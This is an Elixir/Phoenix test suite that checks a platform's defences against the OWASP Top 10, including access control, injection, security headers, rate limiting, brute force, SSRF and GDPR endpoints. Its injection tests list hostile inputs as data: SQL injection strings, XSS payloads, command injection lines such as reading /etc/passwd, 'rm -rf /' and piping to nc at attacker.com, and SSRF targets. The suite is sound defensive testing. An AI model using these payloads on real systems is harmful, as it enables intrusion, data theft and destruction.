defmodule PrismaticPlatform.Security.ComprehensiveSecurityTest do
  @moduledoc """
  Comprehensive security test suite covering OWASP Top 10 and platform security.

  This test suite validates:
  - OWASP Top 10 protection mechanisms
  - Authentication and authorization security
  - Input validation and injection prevention
  - Security configuration and hardening
  - Incident response and monitoring
  - GDPR compliance mechanisms
  - API security controls

  Run with: mix test --only security
  """

  use ExUnit.Case, async: false
  import Plug.Conn
  import Phoenix.ConnTest

  alias PrismaticWeb.Security.{InputValidation, SecurityMonitoring, IncidentResponse}
  alias PrismaticCore.Auth.RBAC
  alias PrismaticApi.Security.ApiHardening

  @endpoint PrismaticWebWeb.Endpoint

  @moduletag :security

  describe "OWASP A01: Broken Access Control" do
    @tag :owasp_a01
    test "prevents unauthorized access to protected resources" do
      # Test without authentication
      conn = build_conn()
      |> get("/api/v1/admin/users")

      assert conn.status == 401
      assert json_response(conn, 401)["error"] == "unauthorized"
    end

    @tag :owasp_a01
    test "prevents privilege escalation" do
      # Create user with limited permissions
      user_id = "test-user-#{:rand.uniform(10000)}"
      RBAC.assign_role(user_id, :user)

      # Try to access admin resource
      conn = build_authenticated_conn(user_id)
      |> get("/api/v1/admin/system/config")

      assert conn.status == 403
      assert json_response(conn, 403)["error"] == "insufficient_permissions"
    end

    @tag :owasp_a01
    test "validates RBAC permissions correctly" do
      user_id = "admin-user-#{:rand.uniform(10000)}"
      RBAC.assign_role(user_id, :mcp_admin)

      assert RBAC.authorized?(user_id, "mcp:read")
      assert RBAC.authorized?(user_id, "mcp:write")
      refute RBAC.authorized?(user_id, "system:admin")
    end

    @tag :owasp_a01
    test "prevents IDOR (Insecure Direct Object Reference)" do
      user1_id = "user1-#{:rand.uniform(10000)}"
      user2_id = "user2-#{:rand.uniform(10000)}"

      # User 1 tries to access User 2's data
      conn = build_authenticated_conn(user1_id)
      |> get("/api/v1/users/#{user2_id}/profile")

      assert conn.status in [403, 404]
    end
  end

  describe "OWASP A02: Cryptographic Failures" do
    @tag :owasp_a02
    test "enforces HTTPS in production" do
      original_env = System.get_env("MIX_ENV")
      System.put_env("MIX_ENV", "prod")

      conn = build_conn()
      |> put_req_header("x-forwarded-proto", "http")
      |> get("/")

      # Should redirect to HTTPS or reject
      assert conn.status in [301, 302, 426]

      if original_env, do: System.put_env("MIX_ENV", original_env), else: System.delete_env("MIX_ENV")
    end

    @tag :owasp_a02
    test "uses secure password hashing" do
      password = "test_password_123"

      # Test Bcrypt/Argon2 usage
      hash = Bcrypt.hash_pwd_salt(password)

      assert String.starts_with?(hash, "$2b$")
      assert Bcrypt.verify_pass(password, hash)
      refute Bcrypt.verify_pass("wrong_password", hash)
    end

    @tag :owasp_a02
    test "validates JWT token security" do
      # Test JWT with proper signatures and claims
      user_id = "test-user-#{:rand.uniform(10000)}"

      # Generate JWT
      {:ok, token, _claims} = Guardian.encode_and_sign(PrismaticWeb.Auth.Guardian, user_id)

      # Validate token
      {:ok, claims} = Guardian.decode_and_verify(PrismaticWeb.Auth.Guardian, token)
      assert claims["sub"] == user_id
      assert claims["exp"] > System.system_time(:second)

      # Test invalid token
      invalid_token = "***REMOVED***"
      assert {:error, _} = Guardian.decode_and_verify(PrismaticWeb.Auth.Guardian, invalid_token)
    end

    @tag :owasp_a02
    test "prevents sensitive data exposure in responses" do
      conn = build_authenticated_conn("admin-user")
      |> get("/api/v1/users")

      response = json_response(conn, 200)

      # Check that sensitive fields are not exposed
      if is_list(response["data"]) do
        Enum.each(response["data"], fn user ->
          refute Map.has_key?(user, "password")
          refute Map.has_key?(user, "hashed_password")
          refute Map.has_key?(user, "secret_key")
        end)
      end
    end
  end

  describe "OWASP A03: Injection" do
    @tag :owasp_a03
    test "prevents SQL injection in input validation" do
      malicious_inputs = [
        "'; DROP TABLE users; --",
        "1' OR '1'='1",
        "UNION SELECT * FROM sensitive_table",
        "'; INSERT INTO users (email) VALUES ('hacked@evil.com'); --"
      ]

      Enum.each(malicious_inputs, fn input ->
        {:error, reason} = InputValidation.security_check(input)
        assert reason == :sql_injection
      end)
    end

    @tag :owasp_a03
    test "prevents XSS attacks in input validation" do
      malicious_inputs = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<iframe src='javascript:alert(\"XSS\")'></iframe>",
        "<svg onload=alert('XSS')>"
      ]

      Enum.each(malicious_inputs, fn input ->
        {:error, reason} = InputValidation.security_check(input)
        assert reason == :xss_detected
      end)
    end

    @tag :owasp_a03
    test "prevents command injection" do
      malicious_inputs = [
        "; cat /etc/passwd",
        "& rm -rf /",
        "| nc attacker.com 1234",
        "`whoami`",
        "$(id)"
      ]

      Enum.each(malicious_inputs, fn input ->
        {:error, reason} = InputValidation.security_check(input)
        assert reason == :command_injection
      end)
    end

    @tag :owasp_a03
    test "sanitizes input properly" do
      dirty_input = "<script>alert('test')</script>Hello World"
      {:ok, clean_input} = InputValidation.sanitize_and_validate(dirty_input, :html)

      refute String.contains?(clean_input, "<script>")
      assert String.contains?(clean_input, "Hello World")
    end

    @tag :owasp_a03
    test "validates API parameters against injection" do
      conn = build_authenticated_conn("test-user")
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/search", %{
        "query" => "'; DROP TABLE users; --",
        "filters" => %{
          "category" => "<script>alert('xss')</script>"
        }
      })

      # Should either reject the request or sanitize the input
      assert conn.status in [400, 422]

      if conn.status == 400 do
        response = json_response(conn, 400)
        assert response["error"] == "validation_failed"
      end
    end
  end

  describe "OWASP A04: Insecure Design" do
    @tag :owasp_a04
    test "implements rate limiting" do
      user_id = "rate-test-user-#{:rand.uniform(10000)}"

      # Make multiple requests rapidly
      responses = Enum.map(1..20, fn _ ->
        build_authenticated_conn(user_id)
        |> post("/api/v1/test", %{"data" => "test"})
      end)

      # Should eventually hit rate limit
      rate_limited = Enum.any?(responses, &(&1.status == 429))
      assert rate_limited, "Rate limiting should be enforced"
    end

    @tag :owasp_a04
    test "implements proper session management" do
      # Test session timeout
      conn = build_conn()
      |> init_test_session(%{})
      |> put_session(:user_id, "test-user")

      # Session should have expiration
      assert get_session(conn, :user_id) == "test-user"

      # Test session invalidation after logout
      conn = conn |> delete("/auth/logout")
      assert get_session(conn, :user_id) == nil
    end

    @tag :owasp_a04
    test "validates business logic constraints" do
      # Test that business rules are enforced at the application level
      user_id = "business-test-user-#{:rand.uniform(10000)}"

      # Example: User cannot approve their own request
      conn = build_authenticated_conn(user_id)
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/requests", %{
        "type" => "access_request",
        "resource" => "admin_panel"
      })

      request_id = json_response(conn, 201)["id"]

      # Try to approve own request
      conn = build_authenticated_conn(user_id)
      |> put_req_header("content-type", "application/json")
      |> put("/api/v1/requests/#{request_id}/approve")

      assert conn.status == 403
    end
  end

  describe "OWASP A05: Security Misconfiguration" do
    @tag :owasp_a05
    test "validates security headers are present" do
      conn = build_conn()
      |> get("/")

      # Check security headers
      assert get_resp_header(conn, "x-frame-options") == ["SAMEORIGIN"]
      assert get_resp_header(conn, "x-content-type-options") == ["nosniff"]
      assert get_resp_header(conn, "x-xss-protection") == ["1; mode=block"]
      assert length(get_resp_header(conn, "content-security-policy")) > 0
    end

    @tag :owasp_a05
    test "validates CSP header configuration" do
      conn = build_conn()
      |> get("/")

      csp_header = get_resp_header(conn, "content-security-policy") |> List.first()

      assert String.contains?(csp_header, "default-src 'self'")
      assert String.contains?(csp_header, "frame-ancestors")
      refute String.contains?(csp_header, "unsafe-inline") or
             String.contains?(csp_header, "'unsafe-inline'")
    end

    @tag :owasp_a05
    test "validates error messages don't leak information" do
      # Test login with non-existent user
      conn = build_conn()
      |> put_req_header("content-type", "application/json")
      |> post("/auth/login", %{
        "email" => "nonexistent@example.com",
        "password" => "wrong_password"
      })

      response = json_response(conn, 401)

      # Error message should be generic
      assert response["message"] in [
        "Invalid credentials",
        "Authentication failed",
        "Login failed"
      ]

      # Should not reveal whether user exists
      refute String.contains?(response["message"], "user not found")
      refute String.contains?(response["message"], "email does not exist")
    end

    @tag :owasp_a05
    test "validates no default credentials exist" do
      # Test that default admin credentials don't work
      default_credentials = [
        {"admin", "admin"},
        {"administrator", "password"},
        {"root", "root"},
        {"admin", "password123"}
      ]

      Enum.each(default_credentials, fn {username, password} ->
        conn = build_conn()
        |> put_req_header("content-type", "application/json")
        |> post("/auth/login", %{
          "email" => "#{username}@localhost",
          "password" => password
        })

        assert conn.status == 401
      end)
    end
  end

  describe "OWASP A06: Vulnerable and Outdated Components" do
    @tag :owasp_a06
    test "validates dependency security" do
      # This test would run security auditing tools
      # For now, just check that critical packages have minimum versions

      deps = Mix.Project.config()[:deps]
      critical_deps = Enum.filter(deps, fn
        {name, _opts} when name in [:phoenix, :ecto, :plug] -> true
        _ -> false
      end)

      assert not Enum.empty?(critical_deps), "Critical dependencies should be defined"

      # In a real implementation, this would check CVE databases
      # or run tools like `mix deps.audit`
    end
  end

  describe "OWASP A07: Identification and Authentication Failures" do
    @tag :owasp_a07
    test "prevents brute force attacks" do
      # Multiple failed login attempts should trigger protection
      failed_attempts = Enum.map(1..15, fn _ ->
        build_conn()
        |> put_req_header("content-type", "application/json")
        |> post("/auth/login", %{
          "email" => "test@example.com",
          "password" => "wrong_password_#{:rand.uniform(1000)}"
        })
      end)

      # Should eventually block or slow down attempts
      later_attempts = Enum.drop(failed_attempts, 10)
      blocked_attempts = Enum.count(later_attempts, &(&1.status == 429))

      assert blocked_attempts > 0, "Brute force protection should be active"
    end

    @tag :owasp_a07
    test "enforces strong password requirements" do
      weak_passwords = [
        "123456",
        "password",
        "abc123",
        "qwerty",
        "test"
      ]

      Enum.each(weak_passwords, fn password ->
        conn = build_conn()
        |> put_req_header("content-type", "application/json")
        |> post("/auth/register", %{
          "email" => "test#{:rand.uniform(10000)}@example.com",
          "password" => password,
          "password_confirmation" => password
        })

        assert conn.status in [400, 422]
        response = json_response(conn, conn.status)
        assert String.contains?(String.downcase(response["message"] || ""), "password")
      end)
    end

    @tag :owasp_a07
    test "validates MFA implementation" do
      user_id = "mfa-test-user-#{:rand.uniform(10000)}"

      # Setup MFA for user
      conn = build_authenticated_conn(user_id)
      |> post("/auth/mfa/setup")

      assert conn.status in [200, 201]

      # Try to access protected resource - should require MFA
      conn = build_authenticated_conn(user_id)
      |> get("/api/v1/admin/sensitive")

      # Should require MFA verification or return MFA challenge
      assert conn.status in [401, 403, 202]
    end
  end

  describe "OWASP A08: Software and Data Integrity Failures" do
    @tag :owasp_a08
    test "validates code integrity checks" do
      # This would check for code signing, checksums, etc.
      # For now, verify that the application starts correctly
      assert Process.whereis(PrismaticWebWeb.Endpoint) != nil
    end

    @tag :owasp_a08
    test "validates audit trail integrity" do
      # Create an audit event
      SecurityMonitoring.log_security_event(:test_event, %{
        test_data: "integrity_test",
        timestamp: System.system_time(:millisecond)
      })

      # Verify event was logged with proper structure
      events = SecurityMonitoring.get_recent_events(limit: 1)
      assert not Enum.empty?(events)

      event = List.first(events)
      assert event[:type] == :test_event
      assert is_map(event[:metadata])
      assert is_integer(event[:timestamp])
    end
  end

  describe "OWASP A09: Security Logging and Monitoring Failures" do
    @tag :owasp_a09
    test "logs security events properly" do
      initial_events = SecurityMonitoring.get_recent_events(limit: 100)

      # Trigger a security event
      SecurityMonitoring.log_security_event(:injection_attempt, %{
        type: :sql_injection,
        input: "test' OR 1=1--",
        ip: "192.168.1.100"
      })

      # Verify event was logged
      new_events = SecurityMonitoring.get_recent_events(limit: 100)
      assert length(new_events) > length(initial_events)

      latest_event = List.first(new_events)
      assert latest_event[:type] == :injection_attempt
      assert latest_event[:metadata][:type] == :sql_injection
    end

    @tag :owasp_a09
    test "triggers incident response for critical events" do
      initial_incidents = IncidentResponse.get_active_incidents()

      # Trigger a critical incident
      IncidentResponse.trigger_immediate_response(:privilege_escalation, %{
        user_id: "test-user",
        attempted_resource: "admin_panel",
        ip: "192.168.1.100"
      })

      # Verify incident was created
      new_incidents = IncidentResponse.get_active_incidents()
      assert length(new_incidents) > length(initial_incidents)

      latest_incident = List.first(new_incidents)
      assert latest_incident[:type] == :privilege_escalation
      assert latest_incident[:response_level] == 4
    end

    @tag :owasp_a09
    test "monitors API usage patterns" do
      user_id = "monitoring-test-user-#{:rand.uniform(10000)}"

      # Generate API usage
      Enum.each(1..5, fn i ->
        build_authenticated_conn(user_id)
        |> get("/api/v1/test/endpoint/#{i}")
      end)

      # This would check that API usage is being monitored
      # For now, just verify that the monitoring system is running
      assert Process.whereis(SecurityMonitoring) != nil
    end
  end

  describe "OWASP A10: Server-Side Request Forgery (SSRF)" do
    @tag :owasp_a10
    test "validates URL input for SSRF prevention" do
      malicious_urls = [
        "http://localhost:3000/admin",
        "http://127.0.0.1:22",
        "http://192.168.1.1/",
        "http://metadata.google.internal/",
        "file:///etc/passwd",
        "ftp://internal.server/secret"
      ]

      Enum.each(malicious_urls, fn url ->
        conn = build_authenticated_conn("test-user")
        |> put_req_header("content-type", "application/json")
        |> post("/api/v1/fetch", %{"url" => url})

        # Should reject internal/suspicious URLs
        assert conn.status in [400, 403, 422]
      end)
    end

    @tag :owasp_a10
    test "validates allowed external URLs only" do
      # Test that only allowed external URLs work
      allowed_url = "https://api.github.com/user"

      conn = build_authenticated_conn("test-user")
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/fetch", %{"url" => allowed_url})

      # Should either succeed or fail gracefully (but not with SSRF error)
      assert conn.status in [200, 400, 422, 503]

      if conn.status == 400 do
        response = json_response(conn, 400)
        refute String.contains?(response["message"] || "", "internal")
      end
    end
  end

  describe "Platform-Specific Security Tests" do
    @tag :platform_security
    test "validates GDPR compliance mechanisms" do
      user_id = "gdpr-test-user-#{:rand.uniform(10000)}"

      # Test data export
      conn = build_authenticated_conn(user_id)
      |> get("/api/v1/gdpr/export")

      assert conn.status in [200, 202]

      # Test data deletion
      conn = build_authenticated_conn(user_id)
      |> delete("/api/v1/gdpr/delete")

      assert conn.status in [200, 202, 204]
    end

    @tag :platform_security
    test "validates agent system security" do
      # Test that agent execution is sandboxed
      conn = build_authenticated_conn("admin-user")
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/agents/execute", %{
        "agent" => "test_agent",
        "task" => "safe_task"
      })

      # Should require proper authorization
      assert conn.status in [200, 202, 403]

      # Malicious agent execution should be blocked
      conn = build_authenticated_conn("regular-user")
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/agents/execute", %{
        "agent" => "system_admin_agent",
        "task" => "delete_all_data"
      })

      assert conn.status == 403
    end

    @tag :platform_security
    test "validates OSINT tool security" do
      # Test that OSINT tools validate their inputs
      conn = build_authenticated_conn("osint-user")
      |> put_req_header("content-type", "application/json")
      |> post("/api/v1/osint/execute", %{
        "tool" => "domain_lookup",
        "target" => "'; DROP TABLE domains; --"
      })

      # Should reject malicious input
      assert conn.status in [400, 422]

      if conn.status == 400 do
        response = json_response(conn, 400)
        assert String.contains?(response["error"] || "", "validation")
      end
    end
  end

  ## Helper Functions

  defp build_authenticated_conn(user_id) do
    {:ok, token, _claims} = Guardian.encode_and_sign(PrismaticWeb.Auth.Guardian, user_id)

    build_conn()
    |> put_req_header("authorization", "Bearer #{token}")
    |> put_req_header("x-api-key", "test-api-key-#{user_id}")
  end

  defp build_conn do
    Phoenix.ConnTest.build_conn()
    |> Plug.Conn.put_private(:phoenix_endpoint, @endpoint)
  end
end
